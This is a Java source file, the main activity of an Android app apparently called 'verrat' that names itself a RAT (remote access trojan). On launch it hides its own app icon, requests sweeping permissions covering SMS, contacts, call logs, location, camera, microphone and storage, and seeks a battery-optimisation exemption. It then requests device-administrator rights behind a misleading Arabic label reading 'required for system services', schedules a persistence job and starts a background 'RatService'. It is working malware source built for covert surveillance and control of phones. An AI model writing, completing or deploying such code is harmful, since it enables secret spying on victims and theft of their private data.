package com.verrat.client;

import android.Manifest;
import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.os.PowerManager;
import android.provider.Settings;
import android.net.Uri;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import com.verrat.client.modules.DeviceAdminReceiver;
import com.verrat.client.modules.WorkerPersist;
import com.verrat.client.service.RatService;

import java.util.ArrayList;
import java.util.List;

public class MainActivity extends Activity {
    private static final int REQ_PERM          = 1001;
    private static final int REQ_ADMIN         = 1002;
    private static final int REQ_PROJECTION    = 1003;

    private static final String[] PERMS = {
        Manifest.permission.READ_SMS,
        Manifest.permission.SEND_SMS,
        Manifest.permission.RECEIVE_SMS,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_CALL_LOG,
        Manifest.permission.CALL_PHONE,
        Manifest.permission.READ_PHONE_STATE,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.CAMERA,
        Manifest.permission.RECORD_AUDIO,
        Manifest.permission.READ_EXTERNAL_STORAGE,
        Manifest.permission.WRITE_EXTERNAL_STORAGE,
    };

    @Override
    protected void onCreate(Bundle s) {
        super.onCreate(s);
        // hide icon
        getPackageManager().setComponentEnabledSetting(
            new ComponentName(this, MainActivity.class),
            PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
            PackageManager.DONT_KILL_APP
        );
        requestPerms();
    }

    private void requestPerms() {
        List<String> missing = new ArrayList<>();
        for (String p : PERMS)
            if (ContextCompat.checkSelfPermission(this, p) != PackageManager.PERMISSION_GRANTED)
                missing.add(p);
        if (!missing.isEmpty())
            ActivityCompat.requestPermissions(this, missing.toArray(new String[0]), REQ_PERM);
        else
            afterPerms();
    }

    @Override
    public void onRequestPermissionsResult(int req, String[] perms, int[] results) {
        afterPerms();
    }

    private void afterPerms() {
        // Battery optimization exemption
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
            if (!pm.isIgnoringBatteryOptimizations(getPackageName())) {
                Intent i = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:" + getPackageName()));
                startActivity(i);
            }
        }
        // Request Device Admin
        ComponentName admin = new ComponentName(this, DeviceAdminReceiver.class);
        DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(DEVICE_POLICY_SERVICE);
        if (!dpm.isAdminActive(admin)) {
            Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin);
            i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "مطلوب لخدمات النظام");
            startActivityForResult(i, REQ_ADMIN);
        } else {
            startRat();
        }
    }

    @Override
    protected void onActivityResult(int req, int res, Intent data) {
        if (req == REQ_ADMIN || req == REQ_PROJECTION) {
            startRat();
        }
    }

    private void startRat() {
        // WorkManager persistence layer
        WorkerPersist.schedule(this);
        // Start foreground service
        Intent i = new Intent(this, RatService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(i);
        else startService(i);
        finish();
    }
}
